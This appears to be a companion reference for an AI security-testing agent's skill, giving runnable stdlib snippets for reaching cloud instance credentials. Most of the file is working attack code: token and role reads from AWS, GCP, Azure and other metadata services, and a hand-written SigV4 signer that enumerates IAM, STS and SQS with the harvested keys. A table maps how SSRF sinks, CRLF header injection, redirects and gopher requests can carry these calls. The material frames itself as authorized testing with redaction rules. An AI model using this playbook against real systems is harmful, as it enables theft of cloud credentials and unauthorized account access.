# No-CLI execution: runnable skeletons

Companion to `skills/cloud-credential-path/SKILL.md`. The image ships `python3` 3.12 with the
standard library only, `curl`, `node` 20 and `jq`. It does not ship `aws`, `gcloud`, `az`, boto3,
botocore or `requests`. Every hop in the skill therefore has a stdlib form, and this file is that
form: copy, substitute the values, record the output through the platform, never paste a secret
into a note.

Rules for every snippet: print identity fields and a SHA-256, never the secret; keep timeouts
short, because an internal address that does not answer should cost seconds; capture the status
and body of a failure as carefully as a success, because the failure is the negative control.

## 1. AWS IMDSv2: token then read

```python
import json, urllib.request

def get(url, headers=None):
    req = urllib.request.Request(url, headers=headers or {})
    return urllib.request.urlopen(req, timeout=5).read()

tok = urllib.request.urlopen(urllib.request.Request(
    "http://169.254.169.254/latest/api/token", method="PUT",
    headers={"X-aws-ec2-metadata-token-ttl-seconds": "21600"}), timeout=5).read().decode()
h = {"X-aws-ec2-metadata-token": tok}
base = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
role = get(base, h).decode().strip()
creds = json.loads(get(base + role, h))
doc = json.loads(get("http://169.254.169.254/latest/dynamic/instance-identity/document", h))
print(doc["accountId"], doc["region"], role, creds["Expiration"])
```

`curl` equivalent, two requests because v2 is staged:

```bash
TOK=$(curl -s -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600' \
  http://169.254.169.254/latest/api/token)
curl -s -H "X-aws-ec2-metadata-token: $TOK" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

`node` equivalent, same two steps: `fetch` the token with `method: "PUT"` and the TTL header,
then `fetch` the role list with `X-aws-ec2-metadata-token` set to the response text.

The negative control is the same GET without the token header, expecting 401 on a v2-required
instance: run it, record the status, do not skip it because "it obviously fails".

## 2. SigV4 by hand: STS and IAM without boto3

SigV4 for a POST query-protocol call with no query string. This covers STS, IAM and any
query-protocol service (SQS, SNS, EC2, RDS, CloudWatch); REST services (S3, Lambda, DynamoDB)
need their own canonical form and are not this snippet.

```python
import datetime, hashlib, hmac, urllib.request

def sign(key, msg):
    return hmac.new(key, msg.encode(), hashlib.sha256).digest()

def aws(ak, sk, token, service, host, body, region="us-east-1"):
    now = datetime.datetime.now(datetime.timezone.utc)
    amzdate, day = now.strftime("%Y%m%dT%H%M%SZ"), now.strftime("%Y%m%d")
    headers = {"content-type": "application/x-www-form-urlencoded; charset=utf-8",
               "host": host, "x-amz-date": amzdate}
    if token:
        headers["x-amz-security-token"] = token
    names = sorted(headers)
    canonical = "\n".join(["POST", "/", "",
                           "".join("%s:%s\n" % (n, headers[n]) for n in names),
                           ";".join(names),
                           hashlib.sha256(body.encode()).hexdigest()])
    scope = "%s/%s/%s/aws4_request" % (day, region, service)
    to_sign = "\n".join(["AWS4-HMAC-SHA256", amzdate, scope,
                         hashlib.sha256(canonical.encode()).hexdigest()])
    key = sign(sign(sign(sign(("AWS4" + sk).encode(), day), region), service), "aws4_request")
    sig = hmac.new(key, to_sign.encode(), hashlib.sha256).hexdigest()
    req = urllib.request.Request("https://" + host + "/", data=body.encode(), method="POST")
    for n, v in headers.items():
        req.add_header(n, v)
    req.add_header("Authorization",
                   "AWS4-HMAC-SHA256 Credential=%s/%s, SignedHeaders=%s, Signature=%s"
                   % (ak, scope, ";".join(names), sig))
    return urllib.request.urlopen(req, timeout=15).read().decode()

print(aws(AK, SK, TOKEN, "sts", "sts.amazonaws.com",
          "Action=GetCallerIdentity&Version=2011-06-15"))
print(aws(AK, SK, TOKEN, "iam", "iam.amazonaws.com",
          "Action=ListAttachedRolePolicies&Version=2010-05-08&RoleName=" + ROLE))
print(aws(AK, SK, TOKEN, "sqs", "sqs.us-east-1.amazonaws.com",
          "Action=ListQueues&Version=2012-11-05"))
```

A false negative usually comes from one of three things: the global STS and IAM endpoints sign
against `us-east-1` whatever the instance region, the session token must be in the signed headers
and in the request, and a clock skew over five minutes yields `SignatureDoesNotMatch`. If
`GetCallerIdentity` fails, the signer is wrong, because that call is never denied by policy.

## 3. STS AssumeRoleWithWebIdentity without a CLI

IRSA and CI tokens: the exchange itself is unsigned, so no prior credential is needed.

```python
import urllib.parse, urllib.request, xml.etree.ElementTree as ET

body = urllib.parse.urlencode({
    "Action": "AssumeRoleWithWebIdentity", "Version": "2011-06-15",
    "RoleArn": ROLE_ARN, "RoleSessionName": "credential-path-check",
    "WebIdentityToken": open(TOKEN_FILE).read().strip(),
})
req = urllib.request.Request("https://sts.amazonaws.com/", data=body.encode(), method="POST",
                             headers={"content-type":
                                      "application/x-www-form-urlencoded; charset=utf-8"})
xml = urllib.request.urlopen(req, timeout=15).read().decode()
creds = {e.tag.split("}")[-1]: (e.text or "") for e in ET.fromstring(xml)
         if e.tag.split("}")[-1] in ("AccessKeyId", "SecretAccessKey", "SessionToken")}
```

The response is XML because STS is a query-protocol service: parse with `xml.etree`. A failure
body names the reason (`InvalidIdentityToken`, or `AccessDenied` quoting the trust-policy
condition), which is the evidence that the token was real but not trusted. Azure's equivalent
exchange sends the projected token as `client_assertion` to
`login.microsoftonline.com/<tenant>/oauth2/v2.0/token`; Google's posts it to
`sts.googleapis.com/v1/token`. Both are unsigned, and both are the reason a CI token is a cloud
path.

## 4. GCP: header, token, scope, bounded read

```python
import json, urllib.request

def gcp(path):
    req = urllib.request.Request(
        "http://metadata.google.internal/computeMetadata/v1/" + path,
        headers={"Metadata-Flavor": "Google"})
    return urllib.request.urlopen(req, timeout=5).read()

project = gcp("project/project-id").decode()
scope_list = gcp("instance/service-accounts/default/scopes").decode().splitlines()
token = json.loads(gcp("instance/service-accounts/default/token"))["access_token"]
info = json.loads(urllib.request.urlopen(urllib.request.Request(
    "https://oauth2.googleapis.com/tokeninfo?access_token=" + token), timeout=15).read())

buckets = json.loads(urllib.request.urlopen(urllib.request.Request(
    "https://storage.googleapis.com/storage/v1/b?project=%s&maxResults=5" % project,
    headers={"Authorization": "Bearer " + token}), timeout=15).read())
print(project, info.get("scope"), [b["name"] for b in buckets.get("items", [])])
```

The negative control is the same first call without the header, expecting 403 with a body naming
`Metadata-Flavor`. The identity form
(`instance/service-accounts/default/identity?audience=<a>&format=full`) is a JWT, decodable
locally, but it is not an access token: spend it against the audience, not the resource APIs.

## 5. Azure: token, local claim decode, ARM read

```python
import base64, json, urllib.request

req = urllib.request.Request(
    "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01"
    "&resource=https%3A%2F%2Fmanagement.azure.com%2F", headers={"Metadata": "true"})
arm = json.loads(urllib.request.urlopen(req, timeout=5).read())["access_token"]
part = arm.split(".")[1]
claims = json.loads(base64.urlsafe_b64decode(part + "=" * (-len(part) % 4)))
subs = json.loads(urllib.request.urlopen(urllib.request.Request(
    "https://management.azure.com/subscriptions?api-version=2022-12-01",
    headers={"Authorization": "Bearer " + arm}), timeout=15).read())
print(claims.get("oid"), claims.get("appid"), claims.get("aud"), subs.get("value"))
```

The claim decode needs no call and no permission, which makes it the cheapest identity proof in
any cloud. Controls: the token call without `Metadata: true` expecting 400, and the ARM call
without the authorization header expecting 401.

## 6. The other providers, one line each

```bash
curl -s http://100.100.100.200/latest/meta-data/ram/security-credentials/
curl -s -H 'Authorization: Bearer Oracle' http://169.254.169.254/opc/v2/instance/
curl -s http://169.254.169.254/metadata/v1.json
curl -s http://169.254.169.254/hetzner/v1/metadata
curl -s http://169.254.42.42/conf?format=json
```

## 7. When the sink is the only egress

You cannot run the snippets locally if the target has no egress. Then the request is encoded into
the vulnerable sink, and what the sink can carry decides the provider path:

| Carrier | Can carry | Cannot carry |
|---|---|---|
| URL parameter or JSON field | path and query on the sink's own host | method other than the sink's, headers, body |
| Header injection (CRLF or a header-name parameter) | arbitrary request headers | a different method, unless the sink also moves it |
| Redirect from an attacker host | a second host; clients differ on forwarding headers | headers the client does not forward |
| Raw HTTP/1.1 through a proxy-like sink or `gopher://` | full request line, method, headers, body | nothing, if the sink supports the scheme |

That table is why IMDSv2 is a decision: a URL-only sink can read AWS v1, Alibaba where the token
is not enforced, and the no-header providers, and it cannot mint a token by itself. GCP and Azure
are closed to it. A raw-request carrier opens everything and is the one worth hunting for once
the URL-only path is exhausted.

## 8. Failure triage

| Symptom | Meaning | Next action |
|---|---|---|
| connection timeout, or an egress-proxy body | egress filtered | record as blocked; do not claim the provider is closed |
| TLS handshake error against 169.254.169.254 | the sink forced https on an http-only service | retry with http, or record a scheme limitation |
| 401 with an AWS error string | IMDSv2 required | attempt the PUT carrier, else closed |
| 403 naming `Metadata-Flavor` | GCP gate reached | record reachability, attempt a header carrier |
| 400 naming a metadata header | Azure gate reached | record reachability, attempt a header carrier |
| 404 from 169.254.170.2 | ECS endpoint without the credential path uuid | needs an env or file read |
| `SignatureDoesNotMatch` | signer bug: region, host, payload hash or session token | fix the signer before reporting scope |
| `AccessDenied` on a list call | the role lacks that action | the bounded read succeeded in bounding the role |
| `ExpiredToken` | the credential aged out | re-read the document once, then stop |
| HTML body from an internal address | not the metadata service | `honeypot_check` before believing it |

## 9. Output discipline and self-check

```python
import hashlib
print({"key_id": creds["AccessKeyId"], "expires": creds["Expiration"],
       "secret_sha256": hashlib.sha256(
           (creds["SecretAccessKey"] + creds["Token"]).encode()).hexdigest()[:32]})
```

Record through the platform (`record_fact`, `traffic_search`, `traffic_blob`) with the request
line, the status, the field names and the timestamp. The secret, the session token and the whole
`SecretAccessKey` never appear in a note, a finding or a chat message, even where the program
allows credential use: the fingerprint is the artefact.

Before claiming a hop: the request line, method and gating header name are recorded with the value
redacted; the response status is recorded both ways; the identity call was made and stored, or its
absence is stated; one bounded read is stored with the permission quote or the denial that bounds
it; the negative control ran and failed as predicted; every closed path has its failing artefact;
and the report language matches what the artefacts prove.
